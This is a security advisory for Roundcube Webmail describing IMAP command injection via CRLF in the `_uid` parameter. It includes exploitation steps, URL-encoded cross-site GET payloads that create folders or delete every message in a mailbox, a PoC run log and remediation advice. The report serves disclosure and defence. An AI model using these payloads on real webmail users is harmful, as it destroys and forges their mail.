# Roundcube Webmail: IMAP command injection via CRLF in the `_uid` parameter (`handlePartBody()` builds a raw FETCH command line)

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Component:** `program/lib/Roundcube/rcube_imap_generic.php` → `handlePartBody()`, reached from `program/actions/mail/headers.php` and `program/actions/mail/viewsource.php` with the attacker-controlled `_uid` parameter
**Vulnerability class:** CWE-93 (Improper Neutralization of CRLF Sequences) → CWE-77 (Command Injection)
**CVSS 3.1:** **8.3 High** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:H/A:H`

---

## 1. Vulnerability principle

Roundcube builds the IMAP `FETCH` command for a message part by string interpolation of `$id` and hands the result straight to `putLine()`, which merely appends CRLF and writes it to the socket:

```php
$request = "{$key} {$cmd} {$id} ({$fetch_mode}.PEEK[{$part}]{$partial})";
```

There is no `escape()`, no `compressMessageSet()`, no validation on this path. The convention elsewhere in the same class is that each caller of `execute()` pre-escapes its own arguments, and this call site follows neither convention. A CR/LF in `$id` therefore terminates the FETCH command and starts a new IMAP command:

```
$id = "1\r\nA9002 CREATE \"PWN\"\r\nA9003 UID FETCH 1"
on the wire:  A0003 UID FETCH 1          <- Roundcube's own tag, truncated to "1"
              A9002 CREATE "PWN"         <- injected, its own tagged command
              A9003 UID FETCH 1 (BODY.PEEK[HEADER])   <- completes the request
```

No literal, no LITERAL+ capability and no framing trick is involved: a single `%0d%0a` in a request parameter that is never validated is sufficient.

## 2. Impact

Any number of CRLF-terminated commands can be placed in the `_uid` parameter and execute against the mail server inside the victim's already-authenticated session. Within that session's mailbox the attacker can:

* create, rename and delete folders;
* `APPEND` forged messages;
* `MOVE`/`COPY` mail and rewrite flags;
* destroy messages irrecoverably with `SELECT` + `STORE 1:* +FLAGS (\Deleted)` + `EXPUNGE` — recorded as 3 messages → 0, with the victim's own INBOX verified unchanged.

Roundcube consumes the IMAP responses, so read-back is limited; the effects are observable to the attacker. The trigger is a single token-less cross-site GET. No attacker account and no non-default configuration are required.

## 3. Affected versions

| Version | SINK | Status |
|---|---|---|
| 1.6.17, 1.6.19 | `rcube_imap_generic.php:2918` | `$request = "$key $cmd $id ($fetch_mode.PEEK[$part]$partial)";` |
| 1.7.4 | `rcube_imap_generic.php:2888` | `$request = "{$key} {$cmd} {$id} ({$fetch_mode}.PEEK[{$part}]{$partial})";` |
| `master` (`1468016e4`, 2026-10-11) | `rcube_imap_generic.php:2902` | same interpolation; only the line number and brace style differ |

Only the line number and brace style change between branches; no validation was added on any branch, and no upstream fix exists at any version, including `master`. Releases below 1.6.17 were not inspected; the honest range is "1.6.17 – 1.6.19 and 1.7.4", with `master` additionally confirmed vulnerable.

The carrier actions exist in 1.6.x as well, at branch-local line offsets:

```
1.7.4    headers.php:33,48          -> rcube_imap.php:2431 get_raw_headers -> :2437 fetchPartHeader
         viewsource.php:39,74       -> rcube_imap.php:2447 print_raw_body
1.6.19   headers.php:45             -> rcube_imap.php:2537 -> :2543 fetchPartHeader
         viewsource.php:76          -> rcube_imap.php:2552 print_raw_body
```

The related advisory CVE-2026-75002 covered IMAP command injection in the search string; it does not involve this path. `handlePartBody()` never calls `escape()`, so nothing was ever removed from it, and the two sinks are independent.

**The sibling path is guarded, which makes the contrast exact.** `fetch()` (`rcube_imap_generic.php:2459`), which serves the other call inside `viewsource.php`, normalises its message set first:

```php
// :2466
$message_set = $this->compressMessageSet($message_set);
// :4093-4105 / :4144 — anything outside [0-9:,*] becomes the literal string 'INVALID'
return preg_match('/[^0-9:,*]/', $messages) ? 'INVALID' : $messages;
```

A CR/LF cannot survive there; the captured traffic shows that branch emitting `UID FETCH INVALID`. `handlePartBody()` calls neither `compressMessageSet()` nor `escape()` and validates nothing — that is the whole defect.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:H/A:H   ->  8.3  High
```

* `AV:N` / `AC:L` — one HTTP GET; deterministic `%0d%0a`, no timing, capability or race dependency.
* `PR:N` — no Roundcube account is required; the attacker only needs the victim to load one URL.
* `UI:R` — the victim must load the attacker's URL (link, image, iframe, redirect).
* `S:U` — the injected commands run inside the victim's own IMAP session with the victim's own credentials, within the authority the webmail client already exercises for that user. Conservative choice; a reviewer treating the mail server as a separate authority would use `S:C` (9.6).
* `I:H` — arbitrary IMAP commands in the victim's mailbox, including forged `APPEND` messages.
* `A:H` — `STORE 1:* +FLAGS (\Deleted)` + `EXPUNGE` empties the selected mailbox irrecoverably; verified 3 → 0.
* `C:L` — responses to the injected commands are consumed by Roundcube's IMAP client and not returned to the attacker; `C:L` rather than `C:N` because the attacker can observe the state changes.

Severity is **High**: the effect is confined to the victim's own mailbox and there is no read-back.

## 5. Preconditions

1. The victim has an active Roundcube webmail session (any account).
2. The victim loads a URL supplied by the attacker. No request token is needed on the `headers` path or on the `viewsource` path without `_save`.
3. Nothing else: no account, no plugin, no non-default configuration, no IMAP capability requirement, no interaction beyond the one page load.

## 6. Exploitation steps

1. Build the `_uid` value — a valid message set followed by CRLF, the injected command, and a trailing valid fetch so the original request still completes:

   ```
   _uid = 1\r\nA9002 CREATE "PWN"\r\nA9003 UID FETCH 1
   ```

2. Deliver it as a cross-site top-level GET to a logged-in user (link, `<img>`, iframe or redirect; the response content does not matter):

   ```
   GET /?_task=mail&_action=headers&_mbox=INBOX&_uid=1%0D%0AA9002%20CREATE%20%22PWN%22%0D%0AA9003%20UID%20FETCH%201
   Referer: https://evil.example/
   ```

3. On the wire the client sends:

   ```
   A0003 UID FETCH 1
   A9002 CREATE "PWN"                      <- injected, its own command
   A9003 UID FETCH 1 (BODY.PEEK[HEADER])
   ```

   The folder is created in the victim's account. The same payload works verbatim through `_action=viewsource`.

4. For a destructive payload use the same carrier with:

   ```
   _uid = 1\r\nA9002 STORE 1:* +FLAGS (\Deleted)\r\nA9003 EXPUNGE\r\nA9004 UID FETCH 1
   ```

   The mailbox selected by `_mbox` is emptied; pointing `_mbox` at another folder redirects the effect.

## 7. SINK code

`program/lib/Roundcube/rcube_imap_generic.php:2848-2894`:

```php
public function handlePartBody($mailbox, $id, $is_uid = false, $part = '', $encoding = null, ...)
{
    if (!$this->select($mailbox)) {          // :2851 the mailbox is selected first
        return false;
    }
    ...
    // format request
    $key = $this->nextTag();                 // :2886
    $cmd = ($is_uid ? 'UID ' : '') . 'FETCH';
    $request = "{$key} {$cmd} {$id} ({$fetch_mode}.PEEK[{$part}]{$partial})";   // :2888

    // send request
    if (!$this->putLine($request)) {         // :2894 appends CRLF and writes; no cleaning
        $this->setError(self::ERROR_COMMAND, "Failed to send {$cmd} command");
        return false;
    }
```

`putLine()` (`:87-118`) performs no CR/LF handling: it appends `"\r\n"` at `:108` and `fwrite()`s the result at `:111`, so the injected lines reach the server verbatim.

## 8. SOURCE code

```php
// program/actions/mail/headers.php:33
$uid = rcube_utils::get_input_string('_uid', rcube_utils::INPUT_GP);
// program/actions/mail/headers.php:48
$source = $rcmail->storage->get_raw_headers($uid);

// program/actions/mail/viewsource.php:39
if ($uid = rcube_utils::get_input_string('_uid', rcube_utils::INPUT_GET)) {
// program/actions/mail/viewsource.php:74
    $rcmail->storage->print_raw_body($uid, empty($_GET['_save']));
```

`rcube_utils::get_input_string()` (`rcube_utils.php:279`) delegates to `parse_input_value()` (`:342-375`), which applies only `strip_tags()` (`:358`) and, for a UTF-8 session, `rcube_charset::clean()` (`:366`); `\r` and `\n` survive both. `viewsource.php:32-33` calls `request_security_check()` **only** when `_save` is set, and `headers.php` has no token check on this path.

Where the value lands in the storage layer:

```php
// program/lib/Roundcube/rcube_imap.php:2431-2438   get_raw_headers()
return $this->conn->fetchPartHeader($this->folder, $uid, true, $part);
// program/lib/Roundcube/rcube_imap.php:2447-2453   print_raw_body()
$this->conn->handlePartBody($this->folder, $uid, true, null, null, true, null, $formatted);
```

`$this->folder` is `$_SESSION['mbox']`, set from `_mbox` — so the attacker also controls which mailbox the FETCH, and therefore the injected commands, applies to.

## 9. Call stack

```
GET /?_task=mail&_action=headers&_mbox=INBOX&_uid=<payload>        (no _token)
  rcmail_action_mail_headers::run()
    program/actions/mail/headers.php:33
      $uid = rcube_utils::get_input_string('_uid', INPUT_GP)
    rcube_imap::get_raw_headers($uid)                              rcube_imap.php:2431
      rcube_imap_generic::fetchPartHeader($this->folder, $uid, true, $part)
        rcube_imap_generic::handlePartBody($mailbox, $id, ...)     rcube_imap_generic.php:2848
          $this->select($mailbox)                                                   :2851
          $request = "{$key} {$cmd} {$id} (BODY.PEEK[...])"                           :2888   (SINK)
          $this->putLine($request)                                                   :2894   (CRLF written as-is)
```

The `viewsource` action reaches the same sink one frame shorter: `viewsource.php:74 -> rcube_imap::print_raw_body() -> handlePartBody()`.

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Self-contained; requires `requests`, everything else is standard library. It first asserts the target's identity — md5 of the four shipped files inside the container against a pristine 1.7.4 tree — and refuses to make any claim if they differ.

| Leg | Payload | Oracle |
|---|---|---|
| `control` | the payload with CR/LF stripped | no folder created |
| `create` | the payload with CR/LF, via `_action=headers` | folder created |
| `viewsource` | the same payload via `_action=viewsource` | folder created |
| `destroy` | `--destructive`: 3 messages in a mailbox the PoC creates, then `STORE 1:* +FLAGS (\Deleted)` + `EXPUNGE` | 3 → 3 (control) → 0 (attack), victim INBOX asserted unchanged |

```bash
python3 poc.py                       # control + create + viewsource
python3 poc.py --destructive         # adds the destructive leg
python3 poc.py --help
```

A folder's existence is checked twice — in the container's Maildir and over a fresh IMAP connection — so the result does not rest on a single oracle. The `destroy` leg names a mailbox the PoC itself creates; the mailbox name is only a value inside `_mbox`, so a real attack would name the victim's `INBOX`.

Recorded run, 2026-10-17, against the official Roundcube 1.7.4 release in container `rcprod2-mail` (nginx + php-fpm + Dovecot + MariaDB), source files bound to the release by content hash:

```
[*] identity: rcprod2-mail:/var/www/roundcube vs pristine 1.7.4
    OK   program/lib/Roundcube/rcube_imap_generic.php
         container=25839dbeaad2f5266b5b9d2bbc5bc16f  reference=25839dbeaad2f5266b5b9d2bbc5bc16f
    OK   program/actions/mail/headers.php
         container=629631bc46f754ee76b775a009ff1d73  reference=629631bc46f754ee76b775a009ff1d73
    OK   program/actions/mail/viewsource.php
         container=de0f560f7df8c4e3c4c2b75ad86271e7  reference=de0f560f7df8c4e3c4c2b75ad86271e7
    OK   program/lib/Roundcube/rcube_imap.php
         container=8dfa22d82f8ca096e384a314f48b225d  reference=8dfa22d82f8ca096e384a314f48b225d
[*] victim session established (asserted)      POST /?_task=login -> "task":"mail"

control (_uid CR/LF stripped):
  A0003 UID FETCH 1A9002 CREATE "P26CTRL169375"A9003 UID FETCH 1 (BODY.PEEK[HEADER])
  A0003 BAD Error in IMAP command UID FETCH: Invalid arguments
  folder created: fs=False  imap_list=False

attack (_uid with CR/LF), _action=headers:
  A0003 UID FETCH 1
  A9002 CREATE "P26INJ169375"                        <- injected, its own tagged command
  A9003 UID FETCH 1 (BODY.PEEK[HEADER])
  A9002 OK Create completed (0.006 + 0.000 + 0.005 secs).
  A9003 OK Fetch completed (0.001 + 0.000 secs).
  folder created: fs=True (.P26INJ169375 in the Maildir)  imap_list=True

attack, _action=viewsource (second carrier, same sink):
  A0004 UID FETCH 1
  A9002 CREATE "P26VSRC169375"
  A9003 UID FETCH 1 (BODY.PEEK[])
  A9002 OK Create completed (0.010 + 0.000 + 0.009 secs).
  folder created: fs=True  imap_list=True

DESTRUCTIVE leg, mailbox P26DST169375 reached through _mbox:
  A0002 SELECT P26DST169375                            <- attacker-selected folder
  control (_uid CR/LF stripped):
    A0003 UID FETCH 1A9002 STORE 1:* +FLAGS (\Deleted)A9003 EXPUNGEA9004 UID FETCH 1 (BODY.PEEK[HEADER])
    A0003 BAD Error in IMAP command UID FETCH: Invalid arguments
  attack (_uid with CR/LF):
    A0003 UID FETCH 1
    A9002 STORE 1:* +FLAGS (\Deleted)
    A9003 EXPUNGE
    A9004 UID FETCH 1 (BODY.PEEK[HEADER])
  message count as the victim: before 3 -> after control 3 -> after attack 0
  collateral check -- victim INBOX: 1 -> 1 (unchanged)

[control]  _uid has NO CR/LF (one line)      HTTP 200  folder made=False
[create]   _uid carries CR/LF (headers)      HTTP 200  folder made=True
[viewsource] same payload, other carrier     HTTP 200  folder made=True
[destroy]  mailbox P26DST169375: before=3  after control=3  after attack=0
VERDICT: IMAP COMMAND INJECTION CONFIRMED via handlePartBody() (token-less cross-site GET)
```

(The `P26...` strings are folder names generated by the PoC's `--prefix`; they are arbitrary sentinels.)

The request is a token-less cross-site GET (`Referer: https://evil.example/index.html`, `Sec-Fetch-Site: cross-site`, session cookie only). The HTTP status is a constant 200 and is **not** the oracle — the two carrier actions call `$rcmail->output->send()` themselves (`headers.php:81`, `viewsource.php:80`), so they never reach the generic 404 at `rcmail.php:295-297`.

## 11. Remediation

1. **Validate `$id` at the sink.** `handlePartBody()` must reject any `$id` that is not a valid message set before building the request. `compressMessageSet()` already does exactly this and is already called by `fetch()` at `:2466`, so reusing it here closes the hole with no new logic. A `preg_match('/^[0-9,:*]+$/')` guard is equivalent; note that `$id` may legitimately carry a parts string in some callers, so validate the set portion rather than blindly validating the whole argument.
2. **Make `putLine()` refuse multi-line input.** An assertion in `putLine()` that no argument contains CR or LF turns this class of bug into a loud failure and covers every caller.
3. **Validate the carriers.** `_uid` should be parsed as an integer (or a bounded UID list) in `headers.php` and `viewsource.php` before it reaches the storage layer.
4. Note for future patches: the per-parameter fix shipped for the search string (CVE-2026-75002, `search.php:223`) leaves this independent sink fully working in the same release.

## 12. Honest boundaries

* The injected commands run in the **victim's own IMAP session with the victim's own credentials**. On a default deployment (one IMAP account per user) this is not cross-account access and not privilege escalation. A wider blast radius would require several users sharing one IMAP login, or a master-user/shared-namespace setup — not reproduced.
* Responses to the injected commands are consumed by Roundcube's IMAP client and are not returned to the attacker, so this is primarily an integrity/availability primitive, not a read primitive. Hence `C:L`.
* The `APPEND` sub-case is constrained when delivered through `_uid`: the injected string must not contain a `.` (the branch taken depends on `strpos($uid, '.')`), so an `APPEND` body cannot contain host names or URLs. `CREATE`, `DELETE`, `RENAME`, `STORE`, `EXPUNGE` and `MOVE` are unaffected.
* A plain `imap LIST` immediately after the request is not a valid oracle — Dovecot caches `LIST`/`SELECT` for minutes. The PoC re-opens a fresh IMAP connection per check.
* The destructive leg is gated behind `--destructive` and operates on a mailbox the PoC creates itself; the mailbox it targets is a line inside the attacker's `_uid`, so the substitution is explicit rather than hidden.
